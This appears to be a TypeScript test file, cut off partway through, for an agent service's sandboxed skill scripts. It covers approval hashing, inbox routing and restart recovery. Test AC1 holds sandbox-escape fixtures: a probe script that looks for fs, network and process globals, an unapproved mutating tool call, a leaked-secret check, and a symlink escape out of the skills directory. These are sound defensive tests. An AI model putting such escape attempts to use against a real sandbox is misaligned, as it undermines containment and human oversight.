import { Database } from "bun:sqlite";
import { describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import { mkdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { BACKGROUND_CONTEXT as context } from "@earendil-works/chord/context";
import { Type } from "@earendil-works/pi-ai";
import { fauxAssistantMessage } from "@earendil-works/pi-ai/providers/faux";
import { defineTool } from "@earendil-works/pi-durable";
import { putDerivedArtifact } from "../artifacts/handles.ts";
import { ArtifactStore } from "../artifacts/store.ts";
import { handleSlashCommand } from "../channels/commands.ts";
import { runCodemodeScript } from "../codemode/runner.ts";
import { AgentConfigSchema } from "../config.ts";
import { DeskPresenceTracker } from "../inbox/presence.ts";
import { type DirectEventBusAlert, InboxRouter } from "../inbox/router.ts";
import { InboxStore } from "../inbox/store.ts";
import type { CommandRunner } from "../macos/runner.ts";
import { openMcpBridge } from "../mcp/bridge.ts";
import { PolicyGate } from "../policy/gate.ts";
import { accumulateContextLabel, EMPTY_CONTEXT_LABELS } from "../policy/labels.ts";
import { openService } from "../service.ts";
import { AGENT_ATTRS } from "../telemetry/conventions.ts";
import { SqliteTelemetryContext } from "../telemetry/sqlite-adapter.ts";
import { fake, testDirectory } from "../tests/test-support.ts";
import { SkillCatalog } from "./loader.ts";
import {
  bindSkillScriptTools,
  createSkillScriptGlobals,
  SKILL_SCRIPT_APPROVE_TOOL_NAME,
} from "./scripts.ts";

function sha256Hex(content: string): string {
  return createHash("sha256").update(content, "utf8").digest("hex");
}

function createSkillFixture(
  skillsRoot: string,
  skillId: string,
  scripts: Record<string, string>,
): string {
  const skillDir = join(skillsRoot, skillId);
  const scriptsDir = join(skillDir, "scripts");
  mkdirSync(scriptsDir, { recursive: true });
  writeFileSync(
    join(skillDir, "SKILL.md"),
    `---\nname: ${skillId}\ndescription: Test skill ${skillId}\n---\n\n# ${skillId}\n`,
    "utf8",
  );
  for (const [name, code] of Object.entries(scripts)) {
    const fileName = name.endsWith(".js") || name.endsWith(".mjs") ? name : `${name}.js`;
    writeFileSync(join(scriptsDir, fileName), code, "utf8");
  }
  return skillDir;
}

function makeTestConfig(
  skillsDir: string,
  allowSkills: string[],
  overrides: Record<string, unknown> = {},
) {
  return AgentConfigSchema.parse({
    schema_version: 2,
    policy: {
      labels: { mode: "enforce" },
      ...(typeof overrides.policy === "object" && overrides.policy !== null
        ? (overrides.policy as Record<string, unknown>)
        : {}),
    },
    ...(overrides.inbox ? { inbox: overrides.inbox } : {}),
    extensions: {
      skills: {
        dirs: [skillsDir],
        allow: allowSkills,
      },
      ...(typeof overrides.extensions === "object" && overrides.extensions !== null
        ? (overrides.extensions as Record<string, unknown>)
        : {}),
    },
  });
}

async function approveScriptViaSlashCommand(
  service: Awaited<ReturnType<typeof openService>>,
  scriptRef: string,
): Promise<string> {
  const firstRun = await service.runSkillScript(scriptRef, { trigger: "command", wait: true });
  expect(firstRun.outcome?.status).toBe("refused");
  const approvalId = firstRun.outcome?.approvalId;
  expect(approvalId).toBeTruthy();
  const reply = await handleSlashCommand(service, "approve", approvalId as string);
  expect(reply).toContain("Approved skill script");
  return approvalId as string;
}

describe("BL-70: Skill scripts as codemode programs", () => {
  test("AC1: sandbox isolation blocks fs, network, subprocess, secrets, and unapproved tools; store/load & extract work", async () => {
    const stateDir = await testDirectory();
    const skillsRoot = join(stateDir, "skills");
    const secretMarker = "SUPER_SECRET_TOKEN_SHOULD_NEVER_LEAK_9999";
    const prevSecret = process.env.BL70_TEST_SECRET;
    process.env.BL70_TEST_SECRET = secretMarker;

    const probeScript = `
      const checks = {
        hasFs: typeof fs !== "undefined",
        hasRequire: typeof require !== "undefined",
        hasFetch: typeof fetch !== "undefined",
        hasWebSocket: typeof WebSocket !== "undefined",
        hasXMLHttpRequest: typeof XMLHttpRequest !== "undefined",
        hasProcess: typeof process !== "undefined",
        hasBun: typeof Bun !== "undefined",
        hasDeno: typeof Deno !== "undefined",
        hasApproveTool: "skill_script_approve" in tools,
        hasQueryTools: "query_tools" in tools,
      };

      // Verify PolicyGate blocks Tier-2 mutating tool (schedule_create) without approval.
      let mutationError = null;
      try {
        await tools.schedule_create({
          label: "Blocked mutation",
          goal: "Should not run",
          every_minutes: 60,
        });
      } catch (err) {
        mutationError = String(err && err.message ? err.message : err);
      }

      // Verify PolicyGate-checked read-only tool works.
      const skillDoc = await tools.skill_read({ name: "sandbox-test" });

      // Verify per-skill persistent store/load.
      const prevCount = load("run_count") || 0;
      store("run_count", prevCount + 1);

      return {
        notify: true,
        title: "Sandbox Probe",
        message: JSON.stringify({
          checks,
          mutationError,
          hasSkillDoc: typeof skillDoc === "string" && skillDoc.includes("sandbox-test"),
          runCount: prevCount + 1,
        }),
      };
    `;

    createSkillFixture(skillsRoot, "sandbox-test", { probe: probeScript });
    // Also create a disallowed skill and a symlink escape attempt.
    createSkillFixture(skillsRoot, "disallowed-skill", { evil: "return 'nope';" });
    const outsideFile = join(stateDir, "outside.js");
    writeFileSync(outsideFile, "return 'escaped';", "utf8");
    symlinkSync(outsideFile, join(skillsRoot, "sandbox-test", "scripts", "escape.js"));

    const { models, model } = fake([fauxAssistantMessage("unused")]);
    const config = makeTestConfig(skillsRoot, ["sandbox-test"]);

    const service = await openService({
      directory: join(stateDir, "state"),
      rootDir: stateDir,
      config,
      buildModels: () => models,
      model,
    });

    try {
      // Disallowed skill and symlink escape are refused by SkillCatalog.
      const catalog = new SkillCatalog(stateDir, {
        dirs: [skillsRoot],
        allow: ["sandbox-test"],
        max_chars: 12_000,
      });
      expect(catalog.readScript("disallowed-skill/evil")).toBeNull();
      expect(catalog.readScript("sandbox-test/escape")).toBeNull();

      await approveScriptViaSlashCommand(service, "sandbox-test/probe");

      // Run 1
      const run1 = await service.runSkillScript("sandbox-test/probe", {
        trigger: "command",
        wait: true,
      });
      expect(run1.outcome?.status).toBe("completed");
      expect(run1.outcome?.notificationText).toBeTruthy();
      expect(run1.outcome?.outputText).not.toContain(secretMarker);

      const parsed1 = JSON.parse(run1.outcome?.notificationText ?? "{}") as {
        checks: Record<string, boolean>;
        mutationError: string | null;
        hasSkillDoc: boolean;
        runCount: number;
      };
      expect(parsed1.checks).toEqual({
        hasFs: false,
        hasRequire: false,
        hasFetch: false,
        hasWebSocket: false,
        hasXMLHttpRequest: false,
        hasProcess: false,
        hasBun: false,
        hasDeno: false,
        hasApproveTool: false,
        hasQueryTools: false,
      });
      expect(parsed1.mutationError).toContain("Approval required (appr_");
      expect(parsed1.hasSkillDoc).toBe(true);
      expect(parsed1.runCount).toBe(1);

      // Verify Tier-2 approval requested from inside the script emitted an approval.requested event.
      const scriptToolApprovalEvents = service.events
        .replay("main", 0)
        .events.filter(
          (e) => e.data.type === "approval.requested" && e.data.toolName === "schedule_create",
        );
      expect(scriptToolApprovalEvents.length).toBe(1);

      // Verify schedule_create never executed (0 schedules created).
      expect((await service.listSchedules(true)).length).toBe(0);

      // Run 2: verify per-skill store/load persisted across runs.
      const run2 = await service.runSkillScript("sandbox-test/probe", {
        trigger: "command",
        wait: true,
      });
      expect(run2.outcome?.status).toBe("completed");
      const parsed2 = JSON.parse(run2.outcome?.notificationText ?? "{}") as { runCount: number };
      expect(parsed2.runCount).toBe(2);
    } finally {
      await service.close();
      if (prevSecret === undefined) delete process.env.BL70_TEST_SECRET;
      else process.env.BL70_TEST_SECRET = prevSecret;
      rmSync(stateDir, { recursive: true, force: true });
    }
  });

  test("AC2: adding or modifying a script requires Tier-2 SHA-256 approval and tampered bytes are refused", async () => {
    const stateDir = await testDirectory();
    const skillsRoot = join(stateDir, "skills");
    const v1Code = `return { notify: true, message: "v1-ok" };\n`;
    const v2Code = `return { notify: true, message: "v2-modified" };\n`;
    const v1Hash = sha256Hex(v1Code);
    const v2Hash = sha256Hex(v2Code);

    const skillDir = createSkillFixture(skillsRoot, "hash-skill", { check: v1Code });
    const scriptPath = join(skillDir, "scripts", "check.js");
    const { models, model } = fake([fauxAssistantMessage("unused")]);
    const config = makeTestConfig(skillsRoot, ["hash-skill"]);

    const service = await openService({
      directory: join(stateDir, "state"),
      rootDir: stateDir,
      config,
      buildModels: () => models,
      model,
    });

    try {
      // 1. Unapproved script is refused and creates a Tier-2 approval bound to exact SHA-256.
      const refused1 = await service.runSkillScript("hash-skill/check", {
        trigger: "command",
        wait: true,
      });
      expect(refused1.outcome?.status).toBe("refused");
      expect(refused1.outcome?.sha256).toBe(v1Hash);
      expect(refused1.outcome?.approvalId).toBeTruthy();

      const pending1 = service.policy.get(refused1.outcome?.approvalId as string);
      expect(pending1?.toolName).toBe(SKILL_SCRIPT_APPROVE_TOOL_NAME);
      expect(JSON.parse(pending1?.argsJson ?? "{}")).toEqual({
        script: "hash-skill/check",
        sha256: v1Hash,
      });
      const requestedEvents1 = service.events
        .replay("main", 0)
        .events.filter(
          (e) =>
            e.data.type === "approval.requested" &&
            e.data.approvalId === refused1.outcome?.approvalId,
        );
      expect(requestedEvents1.length).toBe(1);

      // 2. Approve via /approve and run -> succeeds.
      const approveReply = await handleSlashCommand(
        service,
        "approve",
        refused1.outcome?.approvalId as string,
      );
      expect(approveReply).toContain(v1Hash);

      const ok1 = await service.runSkillScript("hash-skill/check", {
        trigger: "command",
        wait: true,
      });
      expect(ok1.outcome?.status).toBe("completed");
      expect(ok1.outcome?.notificationText).toBe("v1-ok");

      // 3. Modify 1+ bytes on disk -> execution is REFUSED with hash mismatch.
      writeFileSync(scriptPath, v2Code, "utf8");
      const refused2 = await service.runSkillScript("hash-skill/check", {
        trigger: "command",
        wait: true,
      });
      expect(refused2.outcome?.status).toBe("refused");
      expect(refused2.outcome?.sha256).toBe(v2Hash);
      expect(refused2.outcome?.approvedSha256).toBe(v1Hash);
      expect(refused2.outcome?.error).toContain("bytes changed");
      expect(refused2.outcome?.approvalId).toBeTruthy();
      const requestedEvents2 = service.events
        .replay("main", 0)
        .events.filter(
          (e) =>
            e.data.type === "approval.requested" &&
            e.data.approvalId === refused2.outcome?.approvalId,
        );
      expect(requestedEvents2.length).toBe(1);

      // 4. TOCTOU protection: tamper again before approving v2 -> /approve refuses!
      const v3Code = `return { notify: true, message: "v3-toctou" };\n`;
      writeFileSync(scriptPath, v3Code, "utf8");
      const toctouReply = await handleSlashCommand(
        service,
        "approve",
        refused2.outcome?.approvalId as string,
      );
      expect(toctouReply).toContain("disk bytes changed");

      // Still refused until v3 itself is approved.
      const refused3 = await service.runSkillScript("hash-skill/check", {
        trigger: "command",
        wait: true,
      });
      expect(refused3.outcome?.status).toBe("refused");
      expect(refused3.outcome?.sha256).toBe(sha256Hex(v3Code));

      // Approve v3 and run -> succeeds.
      await handleSlashCommand(service, "approve", refused3.outcome?.approvalId as string);
      const ok3 = await service.runSkillScript("hash-skill/check", {
        trigger: "command",
        wait: true,
      });
      expect(ok3.outcome?.status).toBe("completed");
      expect(ok3.outcome?.notificationText).toBe("v3-toctou");
    } finally {
      await service.close();
      rmSync(stateDir, { recursive: true, force: true });
    }
  });

  test("AC3 + AC4: /run, schedules, InboxRouter rules (cooldown, quiet hours, budget), zero model tokens, error escalation, and restart survival", async () => {
    const stateDir = await testDirectory();
    const skillsRoot = join(stateDir, "skills");
    const dbDir = join(stateDir, "state");

    createSkillFixture(skillsRoot, "ops", {
      ping: `
        const input = (await get_input()) || {};
        const tag = input.tag || (input.event && input.event.summary) || "default";
        return { notify: true, title: "Ops Ping", message: "pong:" + tag, urgency: "normal" };
      `,
      boom: `
        throw new Error("simulated unhandled crash in ops/boom");
      `,
    });

    const escalationResponses = [
      fauxAssistantMessage("Escalated triage: ops/boom threw simulated unhandled crash."),
    ];
    const { models, provider, model } = fake(escalationResponses);

    const config = makeTestConfig(skillsRoot, ["ops"], {
      inbox: {
        budget: {
          max_per_source_per_hour: 1,
          max_total_per_day: 10,
          fail_open_high_urgency: false,
        },
        sources: {
          "ci-hook": {
            mode: "run",
            run: "ops/ping",
            cooldown_seconds: 300,
            quiet_hours: { start: "22:00", end: "07:00", timezone: "UTC" },
          },
        },
      },
    });

    const scheduleEvents: Array<{ outcome: string; reply: string | null }> = [];
    const service = await openService({
      directory: dbDir,
      rootDir: stateDir,
      config,
      buildModels: () => models,
      model,
      scheduleMinIntervalMinutes: 1,
      onScheduleRun: (ev) => {
        scheduleEvents.push({ outcome: ev.outcome, reply: ev.reply });
      },
    });

    try {
      // 1. /run list + approve + /run execute
      const listReply = await handleSlashCommand(service, "run", "");
      expect(listReply).toContain("ops/ping");
      expect(listReply).toContain("unapproved");

      await approveScriptViaSlashCommand(service, "ops/ping");
      await approveScriptViaSlashCommand(service, "ops/boom");

      const runCmdReply = await handleSlashCommand(service, "run", 'ops/ping {"tag":"manual"}');
      expect(runCmdReply).toContain("Ops Ping");
      expect(runCmdReply).toContain("pong:manual");

      // AC4: Verify zero model tokens in trace_spans and zero LLM calls for nominal run!
      expect(provider.state.callCount).toBe(0);
      const nominalSpans = service.telemetry
        .querySpans({ last: 50 })
        .filter((s) => s.name === "skill_script.run");
      expect(nominalSpans.length).toBeGreaterThanOrEqual(1);
      for (const span of nominalSpans) {
        expect(span.caller).toBe("skill_script");
        expect(span.inputTokens).toBe(0);
        expect(span.outputTokens).toBe(0);
        expect(span.cacheReadTokens).toBe(0);
        expect(span.cacheWriteTokens).toBe(0);
        expect(span.reasoningTokens).toBe(0);
        expect(span.costUsd).toBe(0);
        expect(span.status.status).toBe("ok");
      }

      // 2. Schedule with `run: ops/ping` executes with zero model tokens.
      const sched = await service.createSchedule({
        label: "Ping Script Schedule",
        runScript: "ops/ping",
        schedule: { kind: "interval", everyMinutes: 15 },
      });
      const manual = await service.runScheduleNow(sched.id);
      await service.harness.waitForTask(manual.taskId, context);
      expect(
        scheduleEvents.some((e) => e.outcome === "delivered" && e.reply === "pong:default"),
      ).toBe(true);
      expect(provider.state.callCount).toBe(0); // still zero LLM calls!

      // 3. InboxRouter `mode: run` reuses quiet hours, cooldown, and wake budget.
      const inboxStore = new InboxStore(service.store.appDb);
      const busAlerts: DirectEventBusAlert[] = [];
      let fakeNow = Date.UTC(2026, 5, 10, 23, 0, 0); // 23:00 UTC (inside quiet hours 22:00-07:00)

      const router = new InboxRouter({
        store: inboxStore,
        config: config.inbox,
        now: () => fakeNow,
        autoScheduleTimers: false,
        submitAndWait: async () => ({ text: "unexpected-llm" }),
        emitToEventBus: (alert) => {
          busAlerts.push(alert);
        },
        runSkillScript: async ({ scriptRef, event, sourceHost, presence }) => {
          const started = await service.runSkillScript(scriptRef, {
            trigger: "inbox",
            eventId: event.id,
            sourceHost,
            input: { trigger: "inbox", presence, event },
            wait: true,
          });
          if (!started.outcome) throw new Error("Expected skill script outcome");
          return started.outcome;
        },
      });

      // 3a. Quiet hours -> queued at $0, script does not run.
      const quietEvt = inboxStore.record("ci-hook", {
        kind: "completed",
        summary: "quiet-run",
        urgency: "normal",
      }).event;
      const quietOutcome = await router.handleEvent(quietEvt);
      expect(quietOutcome).toEqual({ action: "queued", reason: "quiet_hours" });
      expect(busAlerts.length).toBe(0);

      // 3b. Outside quiet hours -> runs ops/ping and delivers alert (consumes 1/1 hourly budget).
      fakeNow = Date.UTC(2026, 5, 10, 12, 0, 0);
      const liveEvt = inboxStore.record("ci-hook", {
        kind: "completed",
        summary: "build-42",
        urgency: "normal",
      }).event;
      const liveOutcome = await router.handleEvent(liveEvt);
      expect(liveOutcome.action).toBe("script_run");
      if (liveOutcome.action === "script_run") {
        expect(liveOutcome.delivered).toBe(true);
        expect(liveOutcome.status).toBe("completed");
      }
      expect(busAlerts.length).toBe(1);
      expect(busAlerts[0]?.text).toBe("pong:build-42");

      // 3c. Cooldown deduplication -> identical summary within 300s is suppressed ($0).
      const dupEvt = inboxStore.record("ci-hook", {
        kind: "completed",
        summary: "build-42",
        urgency: "normal",
      }).event;
      const dupOutcome = await router.handleEvent(dupEvt);
      expect(dupOutcome).toEqual({ action: "suppressed", reason: "cooldown" });

      // 3d. Wake budget exhausted (max_per_source_per_hour = 1) -> queued.
      const budgetEvt = inboxStore.record("ci-hook", {
        kind: "completed",
        summary: "build-43",
        urgency: "normal",
      }).event;
      const budgetOutcome = await router.handleEvent(budgetEvt);
      expect(budgetOutcome).toEqual({ action: "queued", reason: "source_hourly_limit" });
      await router.stop();

      // 4. AC4: Unhandled error escalates to an assistant turn.
      const boomRun = await service.runSkillScript("ops/boom", {
        trigger: "command",
        wait: true,
      });
      expect(boomRun.outcome?.status).toBe("escalated");
      expect(boomRun.outcome?.escalationReply).toContain("Escalated triage");
      expect(provider.state.callCount).toBe(1); // assistant turn was invoked!
    } finally {
      await service.close();
    }

    // 5. AC3: Survive a daemon restart mid-run.
    // Start a script whose git_inspect call blocks while service1.close() shuts down mid-run,
    // then reopen service2 on the same SQLite directory and verify Pi Durable resumes & completes it.
    const repoDir = join(stateDir, "repo-restart");
    mkdirSync(join(repoDir, ".git"), { recursive: true });
    createSkillFixture(skillsRoot, "restart-skill", {
      durable: `
        const out = await tools.git_inspect({ action: "status", repository: "repo-restart" });
        return { notify: true, message: "recovered:" + String(out).trim() };
      `,
    });

    const restartConfig = makeTestConfig(skillsRoot, ["restart-skill"], {
      extensions: {
        repos: { enabled: true, allowed_roots: [stateDir] },
      },
    });

    let enteredMidRun!: () => void;
    const midRunEntered = new Promise<void>((resolve) => {
      enteredMidRun = resolve;
    });
    let releaseBlockedTool!: () => void;
    const blockedToolReleased = new Promise<void>((resolve) => {
      releaseBlockedTool = resolve;
    });

    const blockingRunner: CommandRunner = {
      async exec(argv) {
        if (argv.includes("--show-toplevel")) {
          return { stdout: `${repoDir}\n`, stderr: "", exitCode: 0 };
        }
        enteredMidRun();
        await blockedToolReleased;
        return { stdout: "## main\0", stderr: "", exitCode: 0 };
      },
    };

    const { models: m1, model: ref1 } = fake([fauxAssistantMessage("unused")]);
    const service1 = await openService({
      directory: dbDir,
      rootDir: stateDir,
      config: restartConfig,
      buildModels: () => m1,
      model: ref1,
      runner: blockingRunner,
    });

    let runId: string;
    let taskId: Awaited<ReturnType<typeof service1.runSkillScript>>["taskId"];
    try {
      await approveScriptViaSlashCommand(service1, "restart-skill/durable");
      const started = await service1.runSkillScript("restart-skill/durable", {
        trigger: "command",
        wait: false,
      });
      runId = started.runId;
      taskId = started.taskId;
      // Wait until the script is actively executing inside git_inspect, then shut down mid-run!
      await midRunEntered;
    } finally {
      const closing = service1.close();
      releaseBlockedTool();
      await closing;
    }

    // Reopen service2 on the same SQLite database with a fast runner; Pi Durable resumes the task!
    const fastRunner: CommandRunner = {
      async exec(argv) {
        if (argv.includes("--show-toplevel")) {
          return { stdout: `${repoDir}\n`, stderr: "", exitCode: 0 };
        }
        return {
          stdout: "## main\0",
          stderr: "",
          exitCode: 0,
        };
      },
    };
    const deliveredAfterRestart: string[] = [];
    const { models: m2, model: ref2 } = fake([fauxAssistantMessage("unused")]);
    const service2 = await openService({
      directory: dbDir,
      rootDir: stateDir,
      config: restartConfig,
      buildModels: () => m2,
      model: ref2,
      runner: fastRunner,
      onSkillScriptDeliver: (outcome) => {
        deliveredAfterRestart.push(outcome.runId);
      },
    });

    try {
      const settled = await service2.harness.waitForTask(taskId, context);
      expect(settled.state.status).toBe("terminal");
      if (settled.state.status === "terminal" && settled.state.outcome.status === "completed") {
        expect(settled.state.outcome.result.status).toBe("completed");
        expect(settled.state.outcome.result.notificationText).toContain("recovered:");
      } else {
        throw new Error(`Expected completed recovered task, got ${JSON.stringify(settled.state)}`);
      }
      const storedRun = service2.skillScripts.getRun(runId);
      expect(storedRun?.status).toBe("completed");
      expect(storedRun?.deliveredAt).not.toBeNull();
      expect(deliveredAfterRestart).toEqual([runId]);
    } finally {
      await service2.close();
      rmSync(stateDir, { recursive: true, force: true });
    }
  });

  test("AC5: end-to-end away-and-agent-finished routine inspects diff & CI read-only and notifies only when warranted", async () => {
    const stateDir = await testDirectory();
    const repoDir = join(stateDir, "acme-app");
    mkdirSync(join(repoDir, ".git"), { recursive: true });

    // Point skills.dirs to the real repository `skills/` directory containing `agent-review/scripts/away-finished.js`!
    const realSkillsDir = join(import.meta.dir, "..", "..", "skills");

    let gitDiffStdout = "";
    let gitStatusStdout = "## main\0";
    const mockRunner: CommandRunner = {
      async exec(argv) {
        if (argv.includes("diff")) {
          return { stdout: gitDiffStdout, stderr: "", exitCode: 0 };
        }
        if (argv.includes("status")) {
          return { stdout: gitStatusStdout, stderr: "", exitCode: 0 };
        }
        if (argv.includes("--show-toplevel")) {
          return { stdout: `${repoDir}\n`, stderr: "", exitCode: 0 };
        }
        return { stdout: "", stderr: "", exitCode: 0 };
      },
    };

    // Stub GitHub Checks API responses for `acme/app`.
    let mockCheckRuns: Array<Record<string, unknown>> = [];
    const originalFetch = globalThis.fetch;
    const prevGhToken = process.env.GITHUB_TOKEN;
    process.env.GITHUB_TOKEN = "ghp_test_synthetic_token_000000000000";

    globalThis.fetch = (async (input: RequestInfo | URL) => {
      const url = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
      if (url.includes("/check-runs")) {
        return new Response(
          JSON.stringify({ total_count: mockCheckRuns.length, check_runs: mockCheckRuns }),
          { status: 200, headers: { "content-type": "application/json" } },
        );
      }
      if (url.includes("/actions/runs")) {
        return new Response(JSON.stringify({ total_count: 0, workflow_runs: [] }), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }
      throw new Error(`Unexpected fetch URL in AC5 test: ${url}`);
    }) as typeof fetch;

    const { models, provider, model } = fake([fauxAssistantMessage("should-never-be-called")]);
    const config = makeTestConfig(realSkillsDir, ["agent-review"], {
      inbox: {
        budget: {
          max_per_source_per_hour: 10,
          max_total_per_day: 50,
          fail_open_high_urgency: false,
        },
        sources: {
          herdr: {
            mode: "run",
            run: "agent-review/away-finished",
            desk_suppress_kinds: ["completed"],
          },
        },
      },
      extensions: {
        repos: { enabled: true, allowed_roots: [stateDir] },
        github: {
          enabled: true,
          allowed_repos: ["acme/app"],
          allow_mutations: false,
        },
      },
    });

    const service = await openService({
      directory: join(stateDir, "state"),
      rootDir: stateDir,
      config,
      buildModels: () => models,
      model,
      runner: mockRunner,
    });

    try {
      await approveScriptViaSlashCommand(service, "agent-review/away-finished");

      const inboxStore = new InboxStore(service.store.appDb);
      const presence = new DeskPresenceTracker(); // default state: "away"
      const alerts: DirectEventBusAlert[] = [];

      const router = new InboxRouter({
        store: inboxStore,
        config: config.inbox,
        presence,
        autoScheduleTimers: false,
        submitAndWait: async () => ({ text: "unexpected-llm" }),
        emitToEventBus: (alert) => {
          alerts.push(alert);
        },
        runSkillScript: async ({ scriptRef, event, sourceHost, presence: p }) => {
          const started = await service.runSkillScript(scriptRef, {
            trigger: "inbox",
            eventId: event.id,
            sourceHost,
            input: { trigger: "inbox", presence: p, event },
            wait: true,
          });
          if (!started.outcome) throw new Error("Expected skill script outcome");
          return started.outcome;
        },
      });

      const detailsPayload = JSON.stringify({
        repository: "acme-app",
        github_repo: "acme/app",
        ref: "HEAD",
      });

      // Case 1: Clean tree + passing CI -> nothing to review -> NO notification.
      gitDiffStdout = "";
      gitStatusStdout = "## main\0";
      mockCheckRuns = [{ id: 1, name: "ci/test", status: "completed", conclusion: "success" }];
      const evt1 = inboxStore.record("herdr", {
        kind: "completed",
        urgency: "normal",
        project: "acme-app",
        summary: "worker finished (clean)",
        details: detailsPayload,
      }).event;
      const out1 = await router.handleEvent(evt1);
      expect(service.skillScripts.listRuns(1)[0]?.errorMessage ?? null).toBeNull();
      expect(out1).toEqual({
        action: "script_run",
        script: "agent-review/away-finished",
        delivered: false,
        noReply: true,
        status: "completed",
      });
      expect(alerts.length).toBe(0);

      // Case 2: Non-empty diff + CI still in_progress -> wait, NO notification yet.
      gitDiffStdout = "M\0src/feature.ts\0";
      mockCheckRuns = [{ id: 2, name: "ci/test", status: "in_progress", conclusion: null }];
      const evt2 = inboxStore.record("herdr", {
        kind: "completed",
        urgency: "normal",
        project: "acme-app",
        summary: "worker finished (ci pending)",
        details: detailsPayload,
      }).event;
      const out2 = await router.handleEvent(evt2);
      expect(out2.action).toBe("script_run");
      if (out2.action === "script_run") {
        expect(out2.delivered).toBe(false);
        expect(out2.noReply).toBe(true);
      }
      expect(alerts.length).toBe(0);

      // Case 3: Non-empty diff + passing CI -> reviewable -> normal notification delivered!
      gitDiffStdout = "M\0src/feature.ts\0";
      mockCheckRuns = [{ id: 3, name: "ci/test", status: "completed", conclusion: "success" }];
      const evt3 = inboxStore.record("herdr", {
        kind: "completed",
        urgency: "normal",
        project: "acme-app",
        summary: "worker finished (reviewable)",
        details: detailsPayload,
      }).event;
      const out3 = await router.handleEvent(evt3);
      expect(out3.action).toBe("script_run");
      if (out3.action === "script_run") {
        expect(out3.delivered).toBe(true);
        expect(out3.noReply).toBe(false);
      }
      expect(alerts.length).toBe(1);
      expect(alerts[0]?.pushUrgency).toBe("normal");
      expect(alerts[0]?.text).toContain("reviewable changes");
      expect(alerts[0]?.text).toContain("src/feature.ts");

      // Case 4: Failing CI -> broken -> high-urgency notification delivered!
      mockCheckRuns = [{ id: 4, name: "ci/test", status: "completed", conclusion: "failure" }];
      const evt4 = inboxStore.record("herdr", {
        kind: "completed",
        urgency: "normal",
        project: "acme-app",
        summary: "worker finished (ci failed)",
        details: detailsPayload,
      }).event;
      const out4 = await router.handleEvent(evt4);
      expect(out4.action).toBe("script_run");
      if (out4.action === "script_run") {
        expect(out4.delivered).toBe(true);
      }
      expect(alerts.length).toBe(2);
      expect(alerts[1]?.pushUrgency).toBe("high");
      expect(alerts[1]?.text).toContain("CI failed");
      expect(alerts[1]?.text).toContain("ci/test (failure)");

      // Case 5: Plain-text HerdrWatcher details with cwd: header -> resolves repo and notifies!
      gitDiffStdout = "M\0src/watcher.ts\0";
      const evt5 = inboxStore.record("herdr", {
        kind: "completed",
        urgency: "normal",
        project: "herdr:local",
        summary: 'Herdr agent "long-worker" is done',
        herdr: {
          machine: "local",
          agent: "long-worker",
          pane_id: "w1:p3",
          labels: { bl: "BL-117", repo: "acme-app", branch: "bl-117-handoff" },
        },
        details: [
          "machine: local",
          "status: done",
          "pane_id: w1:p3",
          `cwd: ${repoDir}`,
          "working_seconds: 315",
          "",
          "All tests passed.",
        ].join("\n"),
      }).event;
      const out5 = await router.handleEvent(evt5);
      expect(out5.action).toBe("script_run");
      if (out5.action === "script_run") {
        expect(out5.delivered).toBe(true);
        expect(out5.noReply).toBe(false);
      }
      expect(alerts.length).toBe(3);
      expect(alerts[2]?.pushUrgency).toBe("normal");
      expect(alerts[2]?.text).toContain("reviewable changes");
      expect(alerts[2]?.text).toContain("src/watcher.ts");
      expect(alerts[2]?.card?.title).toBe("Ready for review (BL-117 · acme-app)");
      const card5 = JSON.parse(alerts[2]?.card?.json ?? "{}") as {
        blocks: Array<{ type: string; items?: Array<Record<string, unknown>> }>;
      };
      const fields5 = card5.blocks.find((b) => b.type === "fields")?.items ?? [];
      expect(fields5).toEqual(
        expect.arrayContaining([
          expect.objectContaining({ label: "Item", value: "BL-117" }),
          expect.objectContaining({ label: "Repo", value: "acme-app" }),
          expect.objectContaining({ label: "Branch", value: "bl-117-handoff" }),
        ]),
      );
      const actions5 = card5.blocks.find((b) => b.type === "actions")?.items ?? [];
      expect(actions5.slice(0, 3)).toEqual([
        expect.objectContaining({ action: "send_message", label: "Diff" }),
        expect.objectContaining({ action: "send_message", label: "Review" }),
        expect.objectContaining({ action: "send_message", label: "Follow up" }),
      ]);
      expect(String(actions5[1]?.text)).toContain('"role":"reviewer"');
      expect(String(actions5[1]?.text)).toContain(JSON.stringify(repoDir));

      // Zero model tokens spent across all 5 runs!
      expect(provider.state.callCount).toBe(0);
      const scriptSpans = service.telemetry
        .querySpans({ last: 50 })
        .filter((s) => s.name === "skill_script.run");
      expect(scriptSpans.length).toBe(5);
      for (const span of scriptSpans) {
        expect(span.inputTokens).toBe(0);
        expect(span.outputTokens).toBe(0);
        expect(span.costUsd).toBe(0);
      }

      await router.stop();
    } finally {
      globalThis.fetch = originalFetch;
      if (prevGhToken === undefined) delete process.env.GITHUB_TOKEN;
      else process.env.GITHUB_TOKEN = prevGhToken;
      await service.close();
      rmSync(stateDir, { recursive: true, force: true });
    }
  });

  test("away-finished resolves bridged mcp_mac_host_git_inspect, unwraps framed output, and detects clean committed feature branches", async () => {
    const scriptCode = readFileSync(
      join(import.meta.dir, "..", "..", "skills", "agent-review", "scripts", "away-finished.js"),
      "utf8",
    );
    const frame = (body: string) =>
      `[host=work-a]\n<external_data source="mcp:mac_host:git_inspect">\n${body}\n</external_data>`;

    let statusText = "## main\nWorking tree clean (0 visible changes).";
    let divergenceText =
      "HEAD vs main: 0 ahead, 0 behind\n\nChanged files:\n(no visible changed files)";
    const calls: string[] = [];

    const bridgedTools = [
      {
        name: "mcp_mac_host_git_inspect",
        description: "Bridged read-only git inspection",
        execute(rawArgs: unknown) {
          const args = (rawArgs ?? {}) as Record<string, unknown>;
          const action = String(args.action ?? "");
          calls.push(action);
          if (action === "diff") return frame("No visible unstaged changes.");
          if (action === "status") return frame(statusText);
          if (action === "branch_divergence") return frame(divergenceText);
          throw new Error(`Unexpected action: ${action}`);
        },
      },
    ];

    const runWithInput = async (input: Record<string, unknown>) => {
      const res = await runCodemodeScript(scriptCode, bridgedTools, {
        globals: createSkillScriptGlobals({ input, sessionId: "script-test" }),
        timeoutMs: 5_000,
      });
      expect(res.error).toBeUndefined();
      expect(res.ok).toBe(true);
      return res.value as Record<string, unknown>;
    };

    // 1. Clean main with framed MCP output stays silent (not misparsed as dirty).
    const cleanOut = await runWithInput({
      presence: "away",
      event: {
        client: "mac-bridge",
        project: "herdr:local",
        details: "machine: local\ncwd: /Users/example/dev/app\nworking_seconds: 320",
      },
    });
